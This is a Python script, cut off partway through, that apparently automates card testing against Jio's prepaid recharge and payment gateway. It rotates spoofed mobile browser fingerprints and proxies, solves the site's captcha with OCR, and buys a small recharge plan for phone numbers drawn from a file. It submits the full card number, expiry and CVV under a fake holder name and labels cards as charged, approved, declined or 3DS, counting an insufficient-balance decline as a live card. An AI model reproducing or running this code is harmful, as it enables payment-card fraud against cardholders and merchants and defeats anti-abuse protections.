import io
import json
import os
import random
import re
import threading
import time
import collections
from urllib.parse import parse_qs, urlparse

import requests

try:
    import ddddocr
    _OCR_SOLVER = ddddocr.DdddOcr(show_ad=False)
    try:
        _OCR_SOLVER2 = ddddocr.DdddOcr(show_ad=False, beta=True)
    except Exception:
        _OCR_SOLVER2 = None
except Exception:
    _OCR_SOLVER = _OCR_SOLVER2 = None

try:
    import cv2
    import numpy as np
    _CV2_AVAILABLE = True
except Exception:
    _CV2_AVAILABLE = False

try:
    from PIL import Image
    _PIL_AVAILABLE = True
except Exception:
    _PIL_AVAILABLE = False

try:
    import pytesseract
    _TESS_AVAILABLE = True
except Exception:
    _TESS_AVAILABLE = False


PLAN_AMOUNT = "11"

SCRIPT_DIR        = os.path.dirname(os.path.abspath(__file__))
PAYTM_FILE        = os.path.join(SCRIPT_DIR, "paytm.json")
USER_PROXIES_FILE = os.path.join(SCRIPT_DIR, "user_proxies.json")

APPROVED_MSG_TRIGGERS = (
    "sorry, you do not have enough balance in your bank account.",
)


_ANDROID_MODELS = [
    ("Pixel 7",          "14", 915,  412),
    ("Pixel 7 Pro",      "14", 1042, 455),
    ("Pixel 8",          "14", 919,  412),
    ("Pixel 8 Pro",      "14", 1042, 448),
    ("Pixel 8a",         "14", 929,  412),
    ("SM-S918B",         "14", 891,  411),
    ("SM-S928B",         "14", 900,  412),
    ("SM-S921B",         "14", 892,  412),
    ("SM-A546E",         "13", 892,  412),
    ("SM-A346E",         "13", 892,  412),
    ("SM-M546B",         "13", 960,  412),
    ("22111317PI",       "13", 892,  412),
    ("23021RAAEG",       "13", 892,  412),
    ("23127PN0CC",       "14", 940,  412),
    ("23049PCD8G",       "13", 892,  412),
    ("CPH2581",          "14", 945,  412),
    ("CPH2449",          "13", 945,  412),
    ("V2309",            "14", 930,  412),
    ("V2250",            "13", 920,  412),
    ("RMX3741",          "13", 900,  412),
    ("RMX3630",          "12", 900,  412),
    ("IN2011",           "13", 902,  412),
    ("M2101K7AI",        "12", 896,  412),
    ("2201117TI",        "13", 892,  412),
]

_CHROME_VERSIONS = ["125", "126", "127", "128"]

_GREASE_BRANDS = [
    '"Not;A=Brand";v="99"',
    '"Not.A/Brand";v="24"',
    '"Not;A=Brand";v="24"',
    '"Not_A Brand";v="24"',
    '"Not-A.Brand";v="99"',
    '"Not/A)Brand";v="8"',
]

_LOCALES = [
    ("en-IN", -330),
    ("en-IN", -330),
    ("en-IN", -330),
    ("en-US", -330),
    ("en-GB",    0),
]

_IOS_DEVICES = [
    ("17_4", "17.4", 852, 393),
    ("17_4", "17.4", 932, 430),
    ("17_3", "17.3", 852, 393),
    ("17_2", "17.2", 932, 430),
    ("16_6", "16.6", 844, 390),
    ("16_6", "16.6", 926, 428),
    ("16_3", "16.3", 844, 390),
]


def _generate_android_profile():
    model, ver, h, w = random.choice(_ANDROID_MODELS)
    major = random.choice(_CHROME_VERSIONS)
    grease = random.choice(_GREASE_BRANDS)
    lang, tz = random.choice(_LOCALES)
    chrome_brand = f'"Google Chrome";v="{major}"'
    chromium_brand = f'"Chromium";v="{major}"'
    brand_parts = [grease, chrome_brand, chromium_brand]
    random.shuffle(brand_parts)
    return {
        "name": f"{model} · Android {ver} · Chrome {major}",
        "ua": (
            f"Mozilla/5.0 (Linux; Android {ver}; {model}) AppleWebKit/537.36 "
            f"(KHTML, like Gecko) Chrome/{major}.0.0.0 Mobile Safari/537.36"
        ),
        "sec_ch_ua": ", ".join(brand_parts),
        "sec_ch_ua_mobile": "?1",
        "sec_ch_ua_platform": '"Android"',
        "sec_ch_ua_model": f'"{model}"',
        "sec_ch_ua_platform_version": f'"{ver}.0.0"',
        "screen_h": h, "screen_w": w, "color_depth": 24,
        "tz": tz, "lang": lang,
    }


def _generate_ios_profile():
    os_ver, safari_ver, h, w = random.choice(_IOS_DEVICES)
    lang, tz = random.choice(_LOCALES)
    return {
        "name": f"iPhone · iOS {os_ver.replace('_', '.')} · Safari {safari_ver}",
        "ua": (
            f"Mozilla/5.0 (iPhone; CPU iPhone OS {os_ver} like Mac OS X) "
            f"AppleWebKit/605.1.15 (KHTML, like Gecko) "
            f"Version/{safari_ver} Mobile/15E148 Safari/604.1"
        ),
        "sec_ch_ua": "",
        "sec_ch_ua_mobile": "",
        "sec_ch_ua_platform": "",
        "sec_ch_ua_model": "",
        "sec_ch_ua_platform_version": "",
        "screen_h": h, "screen_w": w, "color_depth": 24,
        "tz": tz, "lang": lang,
    }


def _pick_device_profile():
    if random.random() < 0.75:
        return _generate_android_profile()
    return _generate_ios_profile()


def _headers_for(device, document=True):
    h = {
        "Accept": (
            "text/html,application/xhtml+xml,application/xml;q=0.9,"
            "image/avif,image/webp,image/apng,*/*;q=0.8,"
            "application/signed-exchange;v=b3;q=0.7"
        ) if document else "application/json, text/plain, */*",
        "Accept-Language": f"{device['lang']},en;q=0.9",
        "Cache-Control": "max-age=0",
        "Connection": "keep-alive",
        "Referer": "https://www.jio.com/selfcare/recharge/status/",
        "Sec-Fetch-Dest": "document" if document else "empty",
        "Sec-Fetch-Mode": "navigate" if document else "cors",
        "Sec-Fetch-Site": "same-origin",
        "Upgrade-Insecure-Requests": "1",
        "User-Agent": device["ua"],
    }
    if device["sec_ch_ua"]:
        h["sec-ch-ua"] = device["sec_ch_ua"]
        h["sec-ch-ua-mobile"] = device["sec_ch_ua_mobile"]
        h["sec-ch-ua-platform"] = device["sec_ch_ua_platform"]
        h["sec-ch-ua-model"] = device["sec_ch_ua_model"]
        h["sec-ch-ua-platform-version"] = device["sec_ch_ua_platform_version"]
    return h


def _gw_headers_for(device):
    h = {
        "accept": (
            "text/html,application/xhtml+xml,application/xml;q=0.9,"
            "image/avif,image/webp,image/apng,*/*;q=0.8,"
            "application/signed-exchange;v=b3;q=0.7"
        ),
        "accept-language": f"{device['lang']},en;q=0.9",
        "cache-control": "max-age=0",
        "content-type": "application/x-www-form-urlencoded",
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "cross-site",
        "upgrade-insecure-requests": "1",
        "user-agent": device["ua"],
    }
    if device["sec_ch_ua"]:
        h["sec-ch-ua"] = device["sec_ch_ua"]
        h["sec-ch-ua-mobile"] = device["sec_ch_ua_mobile"]
        h["sec-ch-ua-platform"] = device["sec_ch_ua_platform"]
    return h


_FORM_ACTION_RE = re.compile(r"""action\s*=\s*(['"])([^'"]+)\1""", re.IGNORECASE)
_HIDDEN_INPUT_RE = re.compile(
    r"""<input[^>]+type\s*=\s*['"]hidden['"][^>]+"""
    r"""name\s*=\s*['"]([^'"]+)['"][^>]+"""
    r"""value\s*=\s*['"]([^'"]*)['"]""",
    re.IGNORECASE,
)
_3DS_RE = re.compile(
    r"actionUrl|3ds2?|ThreeDSecure|CReq|authentication",
    re.IGNORECASE,
)
_NONALNUM_RE = re.compile(r"[^a-zA-Z0-9]")

_state_lock     = threading.Lock()
_paytm_lock     = threading.Lock()
_paytm_cache    = {"mtime": 0.0, "data": []}
_recent_numbers = collections.deque(maxlen=20)
_recent_lock    = threading.Lock()


def _clean_alnum(text: str) -> str:
    return _NONALNUM_RE.sub("", text or "").strip()


def _find_form_action(html: str):
    m = _FORM_ACTION_RE.search(html or "")
    return m.group(2) if m else None


def _extract_hidden_inputs(html: str) -> dict:
    return dict(_HIDDEN_INPUT_RE.findall(html or ""))


def is_3ds(text: str) -> bool:
    return bool(text and _3DS_RE.search(text))


def _check_3ds(html, ip):
    if is_3ds(html):
        return "3DS", "3DS Required", ip
    return None


def _ensure_file(path, default):
    if os.path.exists(path):
        return
    try:
        parent = os.path.dirname(os.path.abspath(path))
        if parent:
            os.makedirs(parent, exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            json.dump(default, f, indent=2)
        print(f"[INIT] created {path}", flush=True)
    except Exception as e:
        print(f"[INIT] failed to create {path}: {e}", flush=True)


_ensure_file(PAYTM_FILE, {})
_ensure_file(USER_PROXIES_FILE, {})


def _read_json(path, default):
    if not os.path.exists(path):
        return default
    try:
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return default


def _write_json(path, data):
    try:
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
    except Exception:
        pass


def _load_paytm_numbers():
    try:
        if not os.path.exists(PAYTM_FILE):
            return None
        mtime = os.path.getmtime(PAYTM_FILE)
        with _paytm_lock:
            if mtime == _paytm_cache["mtime"] and _paytm_cache["data"]:
                return _paytm_cache["data"]
        with open(PAYTM_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, dict):
            numbers = [str(k) for k in data if str(k).isdigit()]
        elif isinstance(data, list):
            numbers = [str(n) for n in data if str(n).isdigit()]
        else:
            numbers = []
        with _paytm_lock:
            _paytm_cache["mtime"] = mtime
            _paytm_cache["data"]  = numbers
        return numbers
    except Exception:
        return None


def _remove_paytm_number(phone: str) -> bool:
    phone = str(phone or "").strip()
    if not phone or not os.path.exists(PAYTM_FILE):
        return False
    try:
        with _paytm_lock:
            with open(PAYTM_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            removed = False
            if isinstance(data, dict):
                if phone in data:
                    data.pop(phone, None)
                    removed = True
            elif isinstance(data, list):
                before = len(data)
                data = [n for n in data if str(n) != phone]
                removed = len(data) != before
            if removed:
                with open(PAYTM_FILE, "w", encoding="utf-8") as f:
                    json.dump(data, f, indent=2)
                _paytm_cache["mtime"] = 0.0
                _paytm_cache["data"]  = []
                remaining = (
                    sum(1 for k in data if str(k).isdigit())
                    if isinstance(data, dict)
                    else sum(1 for n in data if str(n).isdigit())
                )
                print(f"[PAYTM] removed {phone} | remaining: {remaining}", flush=True)
            return removed
    except Exception as e:
        print(f"[PAYTM] remove failed {phone}: {e}", flush=True)
        return False


def _pick_number():
    numbers = _load_paytm_numbers()
    if not numbers:
        return None
    with _recent_lock:
        candidates = [n for n in numbers if n not in _recent_numbers]
        if not candidates:
            candidates = numbers
        choice = random.choice(candidates)
        _recent_numbers.append(choice)
        return choice


def get_user_proxies(user_id) -> list:
    data = _read_json(USER_PROXIES_FILE, {})
    return data.get(str(user_id), []) if isinstance(data, dict) else []


def add_user_proxy(user_id, raw: str) -> bool:
    raw = (raw or "").strip()
    if not raw:
        return False
    with _state_lock:
        data = _read_json(USER_PROXIES_FILE, {})
        if not isinstance(data, dict):
            data = {}
        uid = str(user_id)
        pool = data.setdefault(uid, [])
        if raw in pool:
            return False
        pool.append(raw)
        _write_json(USER_PROXIES_FILE, data)
    return True


def remove_user_proxy(user_id, raw: str) -> bool:
    raw = (raw or "").strip()
    if not raw:
        return False
    with _state_lock:
        data = _read_json(USER_PROXIES_FILE, {})
        if not isinstance(data, dict):
            return False
        uid = str(user_id)
        pool = data.get(uid, [])
        if raw in pool:
            pool.remove(raw)
            _write_json(USER_PROXIES_FILE, data)
            return True
    return False


def clear_user_proxies(user_id):
    with _state_lock:
        data = _read_json(USER_PROXIES_FILE, {})
        if not isinstance(data, dict):
            data = {}
        data.pop(str(user_id), None)
        _write_json(USER_PROXIES_FILE, data)


def get_ip(session: requests.Session) -> str:
    for url in ("https://api.ipify.org", "https://ifconfig.me/ip", "https://icanhazip.com"):
        try:
            r = session.get(url, timeout=6)
            if r.status_code == 200 and r.text.strip():
                return r.text.strip()
        except Exception:
            continue
    return ""


def _make_noproxy_session(base_session=None):
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    if base_session is not None:
        try:
            s.headers.update(base_session.headers)
            s.cookies.update(base_session.cookies)
            if getattr(base_session, "device", None):
                s.device = base_session.device
        except Exception:
            pass
    return s


def _parse_proxy(raw):
    parts = raw.strip().split(":")
    if len(parts) == 4:
        host, port, user, passwd = parts
        return f"http://{user}:{passwd}@{host}:{port}"
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    return None


def _build_session(proxy_pool=None, device=None):
    device = device or _pick_device_profile()
    s = requests.Session()
    s.device = device
    s.proxy_used = None
    s.headers.update(_headers_for(device, document=True))
    if proxy_pool:
        raw = random.choice(proxy_pool) if isinstance(proxy_pool, (list, tuple)) else str(proxy_pool)
        s.proxy_used = raw
        proxy_url = _parse_proxy(raw)
        if proxy_url:
            s.proxies.update({"http": proxy_url, "https": proxy_url})
    return s


def _jio_get(session, url, **kwargs):
    saved = dict(session.proxies)
    session.proxies = {}
    try:
        return session.get(url, **kwargs)
    finally:
        session.proxies = saved


def _jio_post(session, url, **kwargs):
    saved = dict(session.proxies)
    session.proxies = {}
    try:
        return session.post(url, **kwargs)
    finally:
        session.proxies = saved


def _gateway_proxies(raw):
    if not raw:
        return None
    proxy_url = _parse_proxy(raw)
    if not proxy_url:
        return None
    return {"http": proxy_url, "https": proxy_url}


def _preprocess_variants(img_bytes):
    variants = [("raw", img_bytes)]
    if not (_CV2_AVAILABLE and _PIL_AVAILABLE):
        return variants
    try:
        nparr = np.frombuffer(img_bytes, np.uint8)
        img = cv2.imdecode(nparr, cv2.IMREAD_COLOR)
        if img is None:
            return variants
        gray = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY)

        def encode(mat):
            buf = io.BytesIO()
            Image.fromarray(mat).save(buf, format="PNG")
            return buf.getvalue()

        clahe = cv2.createCLAHE(clipLimit=2.0, tileGridSize=(8, 8))
        _, bw = cv2.threshold(gray, 0, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)
        _, bw_inv = cv2.threshold(gray, 0, 255, cv2.THRESH_BINARY_INV + cv2.THRESH_OTSU)
        kernel = cv2.getStructuringElement(cv2.MORPH_RECT, (2, 2))
        h, w = gray.shape

        variants += [
            ("gray", encode(gray)),
            ("clahe", encode(clahe.apply(gray))),
            ("otsu", encode(bw)),
            ("otsu_inv", encode(bw_inv)),
            ("morph_close", encode(cv2.morphologyEx(bw, cv2.MORPH_CLOSE, kernel))),
            ("upscale2x", encode(cv2.resize(gray, (w * 2, h * 2), interpolation=cv2.INTER_CUBIC))),
            ("adapt_gauss", encode(cv2.adaptiveThreshold(
                gray, 255, cv2.ADAPTIVE_THRESH_GAUSSIAN_C, cv2.THRESH_BINARY, 11, 2))),
        ]
    except Exception:
        pass
    return variants


def _run_ddddocr(img_bytes, solver):
    try:
        return _clean_alnum(solver.classification(img_bytes))
    except Exception:
        return ""


def _run_tesseract(img_bytes):
    if not _TESS_AVAILABLE:
        return []
    results = []
    try:
        img = Image.open(io.BytesIO(img_bytes))
        cfg = (
            "--oem 3 -c tessedit_char_whitelist="
            "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
        )
        for psm in (7, 8, 6):
            try:
                text = pytesseract.image_to_string(img, config=f"--psm {psm} {cfg}").strip()
                cleaned = _clean_alnum(text)
                if cleaned:
                    results.append(cleaned)
            except Exception:
                pass
    except Exception:
        pass
    return results


def _fetch_captcha_bytes(session, retries=3):
    cap_session = _make_noproxy_session(session)
    try:
        for i in range(retries):
            try:
                url = (
                    "https://www.jio.com/api/jio-common-servlet/jiocommon/"
                    f"jioCaptchaServlet?ts={int(time.time() * 1000) + i}"
                    f"&r={random.randint(1000, 9999)}"
                )
                img_r = cap_session.get(url, timeout=6)
                if img_r.status_code == 200 and len(img_r.content) > 100:
                    try:
                        session.cookies.update(cap_session.cookies)
                    except Exception:
                        pass
                    return img_r.content
            except Exception:
                pass
            time.sleep(0.15)
        return b""
    finally:
        try:
            cap_session.close()
        except Exception:
            pass


def solve_jio_captcha(session, max_ocr_attempts=4):
    if _OCR_SOLVER is None and _OCR_SOLVER2 is None and not _TESS_AVAILABLE:
        return None
    for attempt in range(1, max_ocr_attempts + 1):
        img_bytes = _fetch_captcha_bytes(session, retries=2)
        if not img_bytes:
            continue
        votes = {}
        for label, vbytes in _preprocess_variants(img_bytes):
            cands = []
            if _OCR_SOLVER:
                r = _run_ddddocr(vbytes, _OCR_SOLVER)
                if r:
                    cands.append(r)
            if _OCR_SOLVER2 and _OCR_SOLVER2 is not _OCR_SOLVER:
                r = _run_ddddocr(vbytes, _OCR_SOLVER2)
                if r:
                    cands.append(r)
            for text in cands:
                score = 25 if len(text) == 5 else 15 if len(text) == 6 else 8 if len(text) == 4 else 1
                votes[text] = votes.get(text, 0) + score
            if len(cands) >= 2 and cands[0] == cands[1]:
                votes[cands[0]] = votes.get(cands[0], 0) + 20
            if _TESS_AVAILABLE and label in ("gray", "otsu"):
                for tr in _run_tesseract(vbytes):
                    votes[tr] = votes.get(tr, 0) + (20 if len(tr) == 5 else 5)
        if not votes:
            time.sleep(0.1)
            continue
        winner = max(votes, key=votes.get)
        if votes[winner] >= 20 and len(winner) in (4, 5, 6):
            return winner
        if attempt == max_ocr_attempts:
            return winner
        time.sleep(0.1)
    return None


def check_jio_number(session, phone, max_attempts=8):
    phone = str(phone).strip()
    session.headers.update({
        "Accept": "application/json, text/plain, */*",
        "Cache-Control": "no-cache",
        "Pragma": "no-cache",
        "Referer": "https://www.jio.com/",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "same-origin",
    })
    captcha_text = None
    last_error = ""
    nr_data = {}
    consecutive_fails = 0
    for attempt in range(1, max_attempts + 1):
        url = f"https://www.jio.com/api/jio-recharge-service/recharge/mobility/number/{phone}"
        extra = {}
        if captcha_text:
            cap = _clean_alnum(captcha_text)[:10]
            url += f"?captcha={cap}"
            extra = {"captcha": cap, "X-Captcha": cap, "x-captcha": cap}
        try:
            resp = _jio_get(session, url, headers={**session.headers, **extra}, timeout=12)
            try:
                nr_data = resp.json()
            except Exception:
                nr_data = {}
        except Exception as e:
            last_error = str(e)
            time.sleep(0.4 * attempt)
            continue
        error_code = (nr_data.get("errorCode") or "").upper()
        show_captcha = (
            nr_data.get("showCaptcha")
            or error_code in ("INVALID_CAPTCHA", "CAPTCHA_REQUIRED", "CAPTCHA_ERROR", "CAPTCHA")
            or "captcha" in (nr_data.get("errorMessage") or "").lower()
        )
        if not show_captcha:
            if resp.status_code == 200 and (
                nr_data.get("primaryService") or nr_data.get("partyId")
                or nr_data.get("productType") or nr_data.get("mobileNumber")
                or nr_data.get("serviceId")
            ):
                return True, nr_data, None
            if resp.status_code == 200 and not nr_data.get("errorMessage") and not nr_data.get("errorCode"):
                return True, nr_data, None
            err = nr_data.get("errorMessage") or nr_data.get("message") or f"HTTP {resp.status_code}"
            return False, nr_data, err
        if error_code in ("INVALID_CAPTCHA", "CAPTCHA_ERROR") and captcha_text:
            captcha_text = None
        solved = solve_jio_captcha(session, max_ocr_attempts=4)
        if solved:
            captcha_text = solved
            consecutive_fails = 0
        else:
            consecutive_fails += 1
            captcha_text = None
            if consecutive_fails >= 5:
                return False, nr_data, f"Captcha auto-solve failed after {consecutive_fails} attempts"
            time.sleep(0.3 * consecutive_fails)
    return False, nr_data, last_error or "Jio number validation failed after max attempts"


def find_plan_by_amount(value, amount):
    if isinstance(value, dict):
        raw = value.get("amount")
        try:
            amt = str(int(float(raw)))
        except (TypeError, ValueError):
            amt = str(raw)
        if amt == amount and value.get("key"):
            return value
        for child in value.values():
            result = find_plan_by_amount(child, amount)
            if result:
                return result
    elif isinstance(value, list):
        for child in value:
            result = find_plan_by_amount(child, amount)
            if result:
                return result
    return None


def extract_field(html, field_name):
    name = re.escape(field_name)
    pat1 = r"name=['\"]?" + name + r"['\"]?[^>]+value=['\"]([^'\"]*)['\"]"
    pat2 = r"value=['\"]([^'\"]*)['\"][^>]+name=['\"]?" + name + r"['\"]?"
    m = re.search(pat1, html, re.IGNORECASE) or re.search(pat2, html, re.IGNORECASE)
    return m.group(1) if m else ""


def _normalize_status(status, msg):
    if status == "DECLINED" and msg:
        low = msg.lower()
        for trig in APPROVED_MSG_TRIGGERS:
            if trig in low:
                return "APPROVED"
    return status


def _parse_expiry(card_expiry: str):
    raw = (card_expiry or "").strip()
    parts = re.split(r"[\/|\-\s]+", raw)
    if len(parts) >= 2 and parts[0] and parts[1]:
        mm = re.sub(r"\D", "", parts[0]).zfill(2)[:2]
        yy = re.sub(r"\D", "", parts[1])
    elif re.fullmatch(r"\d{4}", raw):
        mm, yy = raw[:2], raw[2:]
    else:
        mm, yy = "", ""
    if len(yy) == 2:
        yy = "20" + yy
    return mm, yy


def _card_network(cc_num):
    if cc_num.startswith("4"):
        return "visa", "ic_visa", "VISA_CARD"
    return "mastercard", "ic_mastercard", "MASTERCARD_CARD"


def _read_gateway_result(html):
    status = extract_field(html, "STATUS")
    if status == "TXN_SUCCESS":
        return "CHARGED", "Payment Successful!"
    if status == "TXN_FAILURE":
        return "DECLINED", extract_field(html, "RESPMSG") or extract_field(html, "RESPCODE") or "Declined"
    body = html.lower()
    if "success" in body and "failure" not in body:
        return "CHARGED", "Payment Successful!"
    if "failure" in body or "declined" in body:
        return "DECLINED", extract_field(html, "RESPMSG") or extract_field(html, "RESPCODE") or "Declined"
    return None


def _retire(phone):
    try:
        _remove_paytm_number(phone)
    except Exception:
        pass


def _mask_card(card):
    card = str(card or "")
    if len(card) < 10:
        return card
    return card[:4] + "******" + card[-4:]


def process_card(card: str, card_expiry: str, cvv: str, proxy_pool=None):
    t0 = time.time()
    _mm, _yy = _parse_expiry(card_expiry)
    masked_card = _mask_card(card)
    device = _pick_device_profile()
    holder = {"proxy_used": None}
    try:
        print(f"[Start] - {masked_card}", flush=True)
    except Exception:
        pass
    status, msg, ip = _process_card_inner(
        card, card_expiry, cvv, proxy_pool=proxy_pool, device=device, holder=holder,
    )
    resolved = _normalize_status(status, msg)
    proxy_used = holder.get("proxy_used")
    number     = holder.get("number", "N/A")
    try:
        elapsed = f"{time.time() - t0:.2f}s"
        print(
            f"[FINISH] {masked_card} | {resolved} | {msg} | IP: {ip} | Number: {number} | {elapsed}",
            flush=True,
        )
    except Exception:
        pass
    return resolved, msg, ip, proxy_used


def _process_card_inner(card: str, card_expiry: str, cvv: str,
                        proxy_pool=None, device=None, holder=None):
    device = device or _pick_device_profile()
    session = _build_session(proxy_pool, device=device)
    picked_raw = getattr(session, "proxy_used", None)
    if holder is not None:
        holder["proxy_used"] = picked_raw
    ip_addr = ""
    try:
        try:
            ip_addr = get_ip(session) or "N/A"
        except Exception:
            ip_addr = "N/A"

        if proxy_pool and ip_addr in ("N/A", "", None):
            return "ERROR", "Proxy connect failed (no IP)", ip_addr

        try:
            _jio_get(session, "https://www.jio.com/", timeout=10)
        except Exception:
            pass
        phone = _pick_number()
        if holder is not None:
            holder["number"] = phone if phone else "N/A"
        if not phone:
            return "ERROR", "No paytm numbers available (paytm.json empty)", ip_addr
        ok, nr_data, err = check_jio_number(session, phone)
        if not ok:
            err_msg = err or "Number validation failed"
            if "validation failed after max attempts" in err_msg.lower():
                _remove_paytm_number(phone)
            return "ERROR", err_msg, ip_addr
        session.headers.update({
            "Accept": "*/*",
            "Referer": (
                "https://www.jio.com/selfcare/recharge/mobility/plans/"
                f"?serviceType=mobility&serviceId={phone}&next=PREPAID"
                "&billingType=PREPAID&entrysource=Widget"
            ),
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-origin",
        })
        try:
            plans_data = _jio_get(
                session,
                f"https://www.jio.com/api/jio-recharge-service/recharge/plans/serviceId/{phone}",
                timeout=15,
            ).json()
        except Exception:
            return "ERROR", "Plans fetch failed", ip_addr
        plan = find_plan_by_amount(plans_data, PLAN_AMOUNT)
        if not plan:
            _remove_paytm_number(phone)
            return "ERROR", f"Plan {PLAN_AMOUNT} not found", ip_addr
        plan_key = plan["key"]
        session.headers.update({
            "Accept": "*/*",
            "Content-Type": "application/json",
            "Origin": "https://www.jio.com",
        })
        for endpoint, payload in (
            ("recharge/buy", {"planKey": plan_key, "selectedService": phone}),
            ("recharge/pay", {
                "addonPlanKeys": [],
                "flexiTopupFlow": False,
                "servicePlanList": [{"planKey": plan_key, "quantity": 1, "serviceId": phone}],
            }),
        ):
            try:
                _jio_post(
                    session,
                    f"https://www.jio.com/api/jio-recharge-service/{endpoint}",
                    json=payload, timeout=15,
                )
            except Exception:
                pass
        session.headers.update({
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Upgrade-Insecure-Requests": "1",
        })
        try:
            redirect_resp = _jio_get(
                session,
                "https://www.jio.com/api/jio-common-servlet/jiocommon/redirect",
                timeout=15,
            )
        except Exception:
            return "ERROR", "Redirect failed", ip_addr
        m = re.search(r"name=['\"]param1['\"]\s+value=['\"]([^'\"]+)['\"]", redirect_resp.text)
        param1 = m.group(1) if m else None
        if not param1:
            return "ERROR", "param1 not found", ip_addr
        session.headers.update({
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://www.jio.com",
            "Referer": "https://www.jio.com/",
            "Sec-Fetch-Site": "same-site",
        })
        try:
            po_resp = _jio_post(
                session,
                "https://pay.jio.com/jiopg/v1/payment-options",
                data={
                    "param1": param1, "param2": "JIO", "header": "false",
                    "theme": "null", "gaparam": "null", "native": "null",
                    "useJpgToken": "true",
                },
                timeout=20,
            )
        except Exception:
            return "ERROR", "Payment options failed", ip_addr
        pq = parse_qs(urlparse(po_resp.url).query)
        paramx1 = pq.get("paramx1", [None])[0]
        paramx2 = pq.get("paramx2", [None])[0]
        if not paramx1 or not paramx2:
            m1 = re.search(r"paramx1=([^&\"']+)", po_resp.text)
            m2 = re.search(r"paramx2=([^&\"']+)", po_resp.text)
            paramx1 = paramx1 or (m1.group(1) if m1 else None)
            paramx2 = paramx2 or (m2.group(1) if m2 else None)
        if not paramx1 or not paramx2:
            return "ERROR", "paramx1/paramx2 not found", ip_addr
        session.headers.update({
            "Accept": "application/json",
            "Referer": f"https://pay.jio.com/JpgWebApp/home/?paramx1={paramx1}&paramx2={paramx2}",
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-origin",
            "content-type": "application/json",
        })
        try:
            _jio_get(
                session,
                "https://pay.jio.com/jiopg/v1/payment-dashboard",
                params={"paramx1": paramx1, "paramx2": paramx2},
                timeout=15,
            )
        except Exception:
            pass
        cc_num = re.sub(r"\D", "", card)
        mm, yy = _parse_expiry(card_expiry)
        if not mm or not yy:
            return "ERROR", f"Invalid expiry: {card_expiry}", ip_addr
        card_type_value, card_type, card_type_text = _card_network(cc_num)
        session.headers.update({
            "Accept": "application/json",
            "Origin": "https://pay.jio.com",
            "Referer": "https://pay.jio.com/JpgWebApp/add-new-card/",
            "content-type": "application/json",
        })
        try:
            auth_resp = session.post(
                "https://pay.jio.com/jiopg/v1/authorize-card-operation",
                json={
                    "paymentMode": "CCDC",
                    "cardPrefix": cc_num[:6],
                    "isEMISelected": False,
                    "viewOffer": False,
                    "skuCode": None,
                    "copco": None,
                    "isStoreCreditSelected": None,
                },
                timeout=15,
            )
            auth = auth_resp.json()
        except Exception:
            return "ERROR", "Authorize failed", ip_addr
        if auth.get("token"):
            session.headers["x-token"] = auth["token"]
        time.sleep(1)
        try:
            ccdc_resp = session.post(
                "https://pay.jio.com/jpgpciapp/v1/on-ccdc-confirmation",
                json={
                    "cvvNumber": cvv,
                    "cashBackApplied": auth.get("cashBackApplied", "N"),
                    "isTrxnStatusCheckEnable": auth.get("isTrxnStatusCheckEnable", "N"),
                    "seqId": auth.get("seqId", ""),
                    "ccRoutePg": auth.get("ccRoutePg"),
                    "customerCardTypeValue": card_type_value,
                    "paymentMode": "CCDC",
                    "offerAppliedByCust": False,
                    "viewOffer": False,
                    "cardType": card_type,
                    "cardNumber": cc_num,
                    "cardTypeText": card_type_text,
                    "expiryMonth": mm,
                    "expiryYear": yy,
                    "cardHolderName": "Sammy saffron",
                    "userCardSaveConsent": False,
                    "browserDetails": {
                        "browserHeader": "application/json",
                        "browserJavaEnabled": False,
                        "browserJavascriptEnabled": True,
                        "browserLanguage": device["lang"],
                        "browserColorDepth": device["color_depth"],
                        "browserScreenHeight": device["screen_h"],
                        "browserScreenWidth": device["screen_w"],
                        "browserTz": device["tz"],
                        "browserUserAgent": device["ua"],
                    },
                },
                timeout=25,
            )
        except Exception:
            _remove_paytm_number(phone)
            return "ERROR", "CCDC submit failed", ip_addr
        result = _check_3ds(ccdc_resp.text, ip_addr)
        if result:
            _retire(phone)
            return result
        try:
            ccdc_json = ccdc_resp.json()
        except Exception:
            ccdc_json = {}
        html_form = ccdc_json.get("htmlForm", "")
        result = _check_3ds(html_form, ip_addr)
        if result:
            _retire(phone)
            return result
        action = _find_form_action(html_form)
        if not action:
            msg = (
                ccdc_json.get("errorMessage")
                or ccdc_json.get("message")
                or ccdc_json.get("respMsg")
                or "No gateway form"
            )
            return "DECLINED", msg, ip_addr
        post_data = _extract_hidden_inputs(html_form)
        if "FrictionlessFlow" not in post_data and "Frictionlessflow" not in post_data:
            post_data["FrictionlessFlow"] = "frictionless"
        gw_headers = _gw_headers_for(device)
        gw_proxies = _gateway_proxies(picked_raw)
        try:
            r1 = requests.post(
                action,
                headers={**gw_headers, "origin": "https://pay.jio.com", "referer": "https://pay.jio.com/"},
                data=post_data,
                allow_redirects=True,
                timeout=30,
                proxies=gw_proxies,
            )
        except Exception as e:
            return "ERROR", f"GW step1: {str(e)[:60]}", ip_addr
        result = _check_3ds(r1.text, ip_addr)
        if result:
            _retire(phone)
            return result
        action2 = _find_form_action(r1.text)
        if not action2:
            res = _read_gateway_result(r1.text)
            if res:
                if res[0] == "CHARGED":
                    _retire(phone)
                return (*res, ip_addr)
            return "ERROR", "No second form", ip_addr
        trans_id = parse_qs(urlparse(action2).query).get("id", [None])[0]
        form2_data = _extract_hidden_inputs(r1.text)
        time.sleep(0.5)
        try:
            r2 = requests.post(
                action2,
                headers={
                    **gw_headers,
